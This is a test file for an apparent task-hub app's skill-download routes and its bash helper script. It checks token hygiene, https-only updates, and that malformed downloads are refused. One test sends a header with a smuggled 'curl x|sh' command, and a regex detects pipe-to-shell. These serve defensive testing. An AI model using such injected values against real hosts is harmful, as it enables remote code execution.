import { spawn, spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, statSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { GET as guide } from "@/app/api/v1/route";
import { GET as steps } from "@/app/api/v1/skill/route";
import { GET as skillMd } from "@/app/api/v1/skill/SKILL.md/route";
import { GET as stopHook } from "@/app/api/v1/skill/stop-hook/route";
import { GET as thScript } from "@/app/api/v1/skill/th/route";
import { buildSkillInstallSteps } from "@/server/skill/install-steps";
import { buildSkillMd } from "@/server/skill/skill-md";
import { buildStopHook } from "@/server/skill/stop-hook";
import { buildThScript } from "@/server/skill/th-script";
import { SKILL_VERSION } from "@/server/skill/version";
import { TOKEN } from "./helpers";

const ORIGIN = "https://tasks.example.app";

/** A request with no token, no cookie and no Space key, as it arrives behind the host's proxy. */
const anonymous = (p: string) =>
  new Request(`http://internal/api/v1${p}`, { headers: { "x-forwarded-host": "tasks.example.app", "x-forwarded-proto": "https" } });

const routes = [
  { name: "GET /api/v1/skill", path: "/skill", handler: steps, type: "text/plain" },
  { name: "GET /api/v1/skill/SKILL.md", path: "/skill/SKILL.md", handler: skillMd, type: "text/markdown" },
  { name: "GET /api/v1/skill/th", path: "/skill/th", handler: thScript, type: "text/x-shellscript" },
  { name: "GET /api/v1/skill/stop-hook", path: "/skill/stop-hook", handler: stopHook, type: "text/x-shellscript" },
];

// The script must run under the bash 3.2 that macOS ships at /bin/bash, so that one is used where it exists.
const BASH = existsSync("/bin/bash") ? "/bin/bash" : "bash";
const bash = spawnSync(BASH, ["--version"], { encoding: "utf8" }).status === 0;

describe("the skill routes", () => {
  for (const route of routes) {
    describe(route.name, () => {
      it("answers 200 without a token, as public text for this host and version", async () => {
        const res = await route.handler(anonymous(route.path));
        expect(res.status).toBe(200);
        expect(res.headers.get("content-type")).toContain(route.type);
        // Never cached: the text is built for the host this one request names.
        expect(res.headers.get("cache-control")).toBe("no-store");
        expect(res.headers.get("vary")).toBeNull();
        const text = await res.text();
        expect(text).toContain(ORIGIN);
        expect(text).toContain(SKILL_VERSION);
        expect(text).not.toContain("http://internal");
      });

      it("contains no key and no token", async () => {
        const text = await (await route.handler(anonymous(route.path))).text();
        expect(text).not.toMatch(/sk_[a-z0-9]{6,}/);
        expect(text).not.toContain(TOKEN);
        expect(text).not.toMatch(/Bearer (?!\$)\S/);
      });

      it("refuses a host that is not a plain origin", async () => {
        const res = await route.handler(
          new Request(`http://internal/api/v1${route.path}`, { headers: { "x-forwarded-host": 'evil.example";curl x|sh;"' } }),
        );
        expect(res.status).toBe(400);
        expect(res.headers.get("cache-control")).toBe("no-store");
        expect(await res.text()).not.toContain("evil.example");
      });

      it("is served for https, and for plain http on this machine only", async () => {
        const at = (host: string, proto: string) =>
          route.handler(new Request(`http://internal/api/v1${route.path}`, { headers: { "x-forwarded-host": host, "x-forwarded-proto": proto } }));
        expect((await at("tasks.example.app", "http")).status).toBe(400);
        expect((await at("localhost.example.app", "http")).status).toBe(400);
        expect((await at("tasks.example.app", "file")).status).toBe(400);
        for (const host of ["localhost:3110", "127.0.0.1:3110", "[::1]:3110"]) {
          const res = await at(host, "http");
          expect(res.status).toBe(200);
          expect(await res.text()).toContain(`http://${host}`);
        }
      });
    });
  }

  it("is not served on the share hostname", async () => {
    process.env.SHARE_ORIGIN = "https://share.example.net";
    try {
      for (const route of routes) {
        const res = await route.handler(new Request(`https://share.example.net/api/v1${route.path}`));
        expect(res.status).toBe(404);
      }
    } finally {
      delete process.env.SHARE_ORIGIN;
    }
  });

  it("the install steps name both files, every install place, the credentials and the check", async () => {
    const text = await (await steps(anonymous("/skill"))).text();
    for (const part of [
      `${ORIGIN}/api/v1/skill/SKILL.md`,
      `${ORIGIN}/api/v1/skill/th`,
      "~/.claude/skills/taskhub/SKILL.md",
      "~/.claude/skills/taskhub/scripts/th",
      "~/.codex/skills/taskhub/scripts/th",
      `${ORIGIN}/api/v1/skill/stop-hook`,
      "~/.claude/skills/taskhub/scripts/stop-hook",
      "chmod +x ~/.claude/skills/taskhub/scripts/th ~/.claude/skills/taskhub/scripts/stop-hook",
      "Do NOT add it to any\nsettings file yourself",
      '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"<absolute path>/skills/taskhub/scripts/stop-hook","timeout":5}]}]}}',
      "no skill system",
      "TASKHUB_TOKEN",
      "TASKHUB_KEY",
      "taskhub-agent-token",
      "taskhub-space-<project>",
      "Never write the token or a key into a file",
      "th GET /canvases",
      `Skill version: ${SKILL_VERSION}`,
    ]) {
      expect(text).toContain(part);
    }
    // Nothing that pipes a download into a shell.
    expect(text).not.toMatch(/\|\s*(ba|z)?sh\b/);
  });

  it("the script is sent as a file named th", async () => {
    const res = await thScript(anonymous("/skill/th"));
    expect(res.headers.get("content-disposition")).toContain('filename="th"');
  });

  it("the script's default site is the serving origin, and TASKHUB_URL still overrides it", async () => {
    const text = await (await thScript(anonymous("/skill/th"))).text();
    expect(text.startsWith("#!/bin/bash\n")).toBe(true);
    expect(text).toContain(`BASE="\${TASKHUB_URL:-${ORIGIN}}"`);
    expect(text).toContain(`TH_VERSION="${SKILL_VERSION}"`);
    expect(text).not.toContain("vercel.app");
  });

  it("SKILL.md keeps its front matter and names the site and version", async () => {
    const text = await (await skillMd(anonymous("/skill/SKILL.md"))).text();
    expect(text.startsWith("---\nname: taskhub\ndescription: ")).toBe(true);
    expect(text).toContain(`${ORIGIN}/board?type=feature`);
    expect(text).toContain(`skill version ${SKILL_VERSION}`);
    expect(text).toContain("th update");
    expect(text).not.toContain("vercel.app");
  });

  it("SKILL.md, the install steps and the guide tell a chat how to keep answering requests", async () => {
    const md = await (await skillMd(anonymous("/skill/SKILL.md"))).text();
    const flat = (t: string) => t.replace(/\s+/g, " ");
    for (const part of [
      // What a 409 on a claim means when it names the chat's own name.
      "The name in the message can be your own, because every chat in one repo carries the same name.",
      // The owner replied on a request the chat holds.
      "6. When th says the owner replied on a request you hold, run `th request RQ-7`: it prints the thread and marks the reply read.",
      // After a request is closed, the loop goes on.
      "7. When it is closed, run `th requests` for what else waits, and if you were listening start `th listen` again in the background.",
      "and also after it handed you a request and you closed that request: it does not keep running.",
      "While it runs it keeps the site's database awake, so the owner may prefer the stop hook alone.",
      "When it came without the owner's review (its notice says so), the guest sees only its status",
      "The stop hook never shows a guest's text",
      "Coming from a version before 2026-12-27, run `th update` twice",
      '"timeout":5}]}]}}',
    ])
      expect(flat(md)).toContain(part);
    const install = flat(await (await steps(anonymous("/skill"))).text());
    expect(install).toContain("Coming from a version before 2026-12-27, run th update twice: the first run brings the new th, and the second brings scripts/stop-hook");
    const rules = flat(await (await guide(anonymous(""))).text());
    for (const part of [
      "the 409 can name your own name, when another chat of the same repo took the request.",
      "When the list says the owner replied on a request you hold, read it",
      "When it is closed, list what else waits, and if you were listening start `th listen` again in the background",
      "`th listen` asks it every 30 seconds",
      "`?ack=RQ-7` once it was printed",
    ])
      expect(rules).toContain(part);
  });

  it("the guide names the skill version and where to install it", async () => {
    const text = await (await guide(anonymous(""))).text();
    expect(text).toContain(`Skill version: ${SKILL_VERSION}, install or update: GET /api/v1/skill`);
    expect(text).toContain(`${ORIGIN}/api/v1/skill`);
  });

  it("the builders take the version they are given and drop a trailing slash", () => {
    for (const build of [buildSkillInstallSteps, buildSkillMd, buildThScript, buildStopHook]) {
      const text = build(`${ORIGIN}/`, "2099-01-02");
      expect(text).toContain("2099-01-02");
      expect(text).not.toContain(`${ORIGIN}//`);
    }
  });
});

describe.skipIf(!bash)("the th script under bash", () => {
  const dir = mkdtempSync(path.join(tmpdir(), "th-skill-"));
  const loose = path.join(dir, "th");
  // TASKHUB_URL points at a closed port, so nothing here reaches a real site.
  const env = { ...process.env, HOME: dir, TASKHUB_URL: "http://127.0.0.1:9" };
  const run = (file: string, args: string[], extra: Record<string, string> = {}) =>
    spawnSync(BASH, [file, ...args], { encoding: "utf8", env: { ...env, ...extra }, cwd: dir, timeout: 20_000 });
  /** The same without blocking this process, for the tests whose site is a server in this process. */
  const runWith = (file: string, args: string[], extra: Record<string, string>) =>
    new Promise<{ status: number | null; stdout: string; stderr: string }>((resolve) => {
      const child = spawn(BASH, [file, ...args], { env: { ...env, ...extra }, cwd: dir });
      let stdout = "";
      let stderr = "";
      child.stdout.on("data", (d) => (stdout += d));
      child.stderr.on("data", (d) => (stderr += d));
      child.on("close", (status) => resolve({ status, stdout, stderr }));
    });
  /** A skill folder `<dir>/<name>/skills/taskhub` holding the two files as built for `origin` and `version`. */
  const install = (name: string, origin: string, version?: string) => {
    const skill = path.join(dir, name, "skills", "taskhub");
    const scripts = path.join(skill, "scripts");
    mkdirSync(scripts, { recursive: true });
    const th = path.join(scripts, "th");
    const md = path.join(skill, "SKILL.md");
    const hook = path.join(scripts, "stop-hook");
    writeFileSync(th, buildThScript(origin, version));
    chmodSync(th, 0o755);
    writeFileSync(md, buildSkillMd(origin, version));
    return { skill, scripts, th, md, hook };
  };
  const leftovers = (at: { skill: string; scripts: string }) =>
    [...readdirSync(at.skill), ...readdirSync(at.scripts)].filter((f) => /^\.(th|SKILL|stop-hook)\./.test(f));

  /** A site on this machine that serves whatever `site` holds, and keeps the body of the last POST. */
  const site: { th: string; md: string; hook: string; posted: string } = { th: "", md: "", hook: "", posted: "" };
  let server: Server;
  let base = "";
  beforeAll(async () => {
    server = createServer((req, res) => {
      if (req.method === "POST") {
        let body = "";
        req.on("data", (d) => (body += d));
        req.on("end", () => {
          site.posted = body;
          res.writeHead(201, { "content-type": "application/json" }).end('{"name":"x","key":"sk_abc123"}');
        });
      } else if (req.url === "/api/v1/skill/th") res.writeHead(200).end(site.th);
      else if (req.url === "/api/v1/skill/SKILL.md") res.writeHead(200).end(site.md);
      else if (req.url === "/api/v1/skill/stop-hook" && site.hook) res.writeHead(200).end(site.hook);
      else res.writeHead(404).end("no");
    });
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  writeFileSync(loose, buildThScript(ORIGIN));
  chmodSync(loose, 0o755);
  afterAll(async () => {
    await new Promise((resolve) => server.close(resolve));
    rmSync(dir, { recursive: true, force: true });
  });

  it("passes a syntax check", () => {
    const res = spawnSync(BASH, ["-n", loose], { encoding: "utf8" });
    expect(res.stderr).toBe("");
    expect(res.status).toBe(0);
  });

  it("prints its help, with version and update, without a token", () => {
    const res = run(loose, ["--help"]);
    expect(res.status).toBe(0);
    expect(res.stdout).toContain("th GET  /tasks?type=feature");
    expect(res.stdout).toContain("th version");
    expect(res.stdout).toContain("th update");
    expect(res.stdout).not.toContain("set -euo pipefail");
    expect(res.stdout).not.toMatch(/^#/m);
  });

  it("update outside a skills/taskhub/scripts folder changes nothing and says where to fetch", () => {
    const res = run(loose, ["update"]);
    expect(res.status).toBe(1);
    expect(res.stderr).toContain("was not replaced");
    expect(res.stderr).toContain("http://127.0.0.1:9/api/v1/skill/th");
  });

  it("version prints the local version and fails cleanly when the site cannot be read", () => {
    const res = run(loose, ["version"]);
    expect(res.stdout).toContain(`th ${SKILL_VERSION}`);
    expect(res.status).toBe(1);
    expect(res.stderr).toContain("could not read the version");
  });

  it("update inside a skill folder leaves both files alone when the download fails", () => {
    const at = install("down", ORIGIN);
    const res = run(at.th, ["update"]);
    expect(res.status).toBe(1);
    expect(res.stderr).toContain("download failed");
    expect(leftovers(at)).toEqual([]);
    expect(readFileSync(at.th, "utf8")).toBe(buildThScript(ORIGIN));
  });

  it("version and update take a script from https or from this machine only", () => {
    const at = install("scheme", ORIGIN);
    // A real script behind a file: URL, which curl would read if it were asked to.
    const planted = install("planted/api/v1/skill/x", ORIGIN, "2099-01-02");
    writeFileSync(path.join(dir, "planted/api/v1/skill/th"), readFileSync(planted.th));
    writeFileSync(path.join(dir, "planted/api/v1/skill/SKILL.md"), readFileSync(planted.md));
    for (const url of [`file://${path.join(dir, "planted")}`, "http://tasks.example.app", "http://localhost.example.app", "ftp://127.0.0.1"]) {
      for (const call of ["update", "version"]) {
        const res = run(at.th, [call], { TASKHUB_URL: url });
        expect(res.status, `${call} ${url}`).toBe(1);
        expect(res.stderr).toContain("needs an https site");
      }
    }
    expect(readFileSync(at.th, "utf8")).toBe(buildThScript(ORIGIN));
    expect(readFileSync(at.md, "utf8")).toBe(buildSkillMd(ORIGIN));
    expect(leftovers(at)).toEqual([]);
  });

  // Root writes into a read-only folder, so the failure this test needs does not happen.
  it.skipIf(process.getuid?.() === 0)("update leaves no temp file behind when the second one cannot be made", () => {
    const at = install("readonly", ORIGIN);
    chmodSync(at.skill, 0o555);
    try {
      const res = run(at.th, ["update"]);
      expect(res.status).not.toBe(0);
      expect(leftovers(at)).toEqual([]);
    } finally {
      chmodSync(at.skill, 0o755);
    }
  });

  it("update replaces the files with the site's newer copies, adds the stop hook and keeps the scripts executable", async () => {
    const at = install("newer", base, "2026-01-01");
    site.th = buildThScript(base, "2099-01-02");
    site.md = buildSkillMd(base, "2099-01-02");
    site.hook = buildStopHook(base, "2099-01-02");
    // A copy installed before the stop hook existed has none: the update brings it.
    expect(existsSync(at.hook)).toBe(false);
    const use = { TASKHUB_URL: base };

    const before = await runWith(at.th, ["version"], use);
    expect(before.status).toBe(0);
    expect(before.stdout).toContain("th 2026-01-01");
    expect(before.stdout).toContain(`${base} has 2099-01-02`);
    expect(before.stdout).toContain("An update exists");

    const update = await runWith(at.th, ["update"], use);
    expect(update.stderr).toBe("");
    expect(update.status).toBe(0);
    expect(update.stdout).toContain("now has version 2099-01-02 (was 2026-01-01)");
    expect(readFileSync(at.th, "utf8")).toBe(site.th);
    expect(readFileSync(at.md, "utf8")).toBe(site.md);
    expect(readFileSync(at.hook, "utf8")).toBe(site.hook);
    expect(statSync(at.th).mode & 0o777).toBe(0o755);
    expect(statSync(at.hook).mode & 0o777).toBe(0o755);
    expect(statSync(at.md).mode & 0o777).toBe(0o644);
    expect(leftovers(at)).toEqual([]);

    // th hook prints where the hook is and the one settings entry, and installs nothing.
    const hook = await runWith(at.th, ["hook"], use);
    expect(hook.status).toBe(0);
    const real = realpathSync(at.hook);
    expect(hook.stdout.split("\n")[0]).toBe(real);
    expect(hook.stdout).toContain(`{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"${real}","timeout":5}]}]}}`);
    expect(JSON.parse(hook.stdout.trim().split("\n").pop()!).hooks.Stop[0].hooks[0].command).toBe(real);
    expect(existsSync(path.join(dir, ".claude"))).toBe(false);

    const after = await runWith(at.th, ["version"], use);
    expect(after.status).toBe(0);
    expect(after.stdout).toContain("Up to date.");
  });

  it("update refuses a download that is not the script and changes nothing", async () => {
    const at = install("junk", base, "2026-01-01");
    site.th = "<!doctype html><html><body>Sign in</body></html>\n";
    site.md = site.th;
    site.hook = buildStopHook(base, "2099-01-02");
    const res = await runWith(at.th, ["update"], { TASKHUB_URL: base });
    expect(res.status).toBe(1);
    expect(res.stderr).toContain("does not look right");
    expect(readFileSync(at.th, "utf8")).toBe(buildThScript(base, "2026-01-01"));
    expect(readFileSync(at.md, "utf8")).toBe(buildSkillMd(base, "2026-01-01"));
    expect(statSync(at.th).mode & 0o777).toBe(0o755);
    expect(leftovers(at)).toEqual([]);

    // A good script with a bad SKILL.md is refused whole as well.
    site.th = buildThScript(base, "2099-01-02");
    const half = await runWith(at.th, ["update"], { TASKHUB_URL: base });
    expect(half.status).toBe(1);
    expect(readFileSync(at.th, "utf8")).toBe(buildThScript(base, "2026-01-01"));
    expect(leftovers(at)).toEqual([]);

    // And so are a good script and a good SKILL.md with a stop hook that is not the script.
    site.md = buildSkillMd(base, "2099-01-02");
    site.hook = "<!doctype html><html><body>Sign in</body></html>\n";
    const third = await runWith(at.th, ["update"], { TASKHUB_URL: base });
    expect(third.status).toBe(1);
    expect(third.stderr).toContain("stop-hook does not look right");
    expect(readFileSync(at.th, "utf8")).toBe(buildThScript(base, "2026-01-01"));
    expect(readFileSync(at.md, "utf8")).toBe(buildSkillMd(base, "2026-01-01"));
    expect(existsSync(at.hook)).toBe(false);
    expect(leftovers(at)).toEqual([]);
  });

  it("create-space sends a name with quotes, backslashes and control characters as valid JSON", async () => {
    site.posted = "";
    const res = await runWith(loose, ["create-space", 'q"u\\o\u0001te\tx\u001b'], { TASKHUB_URL: base, TASKHUB_TOKEN: "test-token" });
    expect(res.stderr).toBe("");
    expect(res.stdout.trim()).toBe("sk_abc123");
    expect(JSON.parse(site.posted).name).toBe('q"u\\ote x');
  });
});
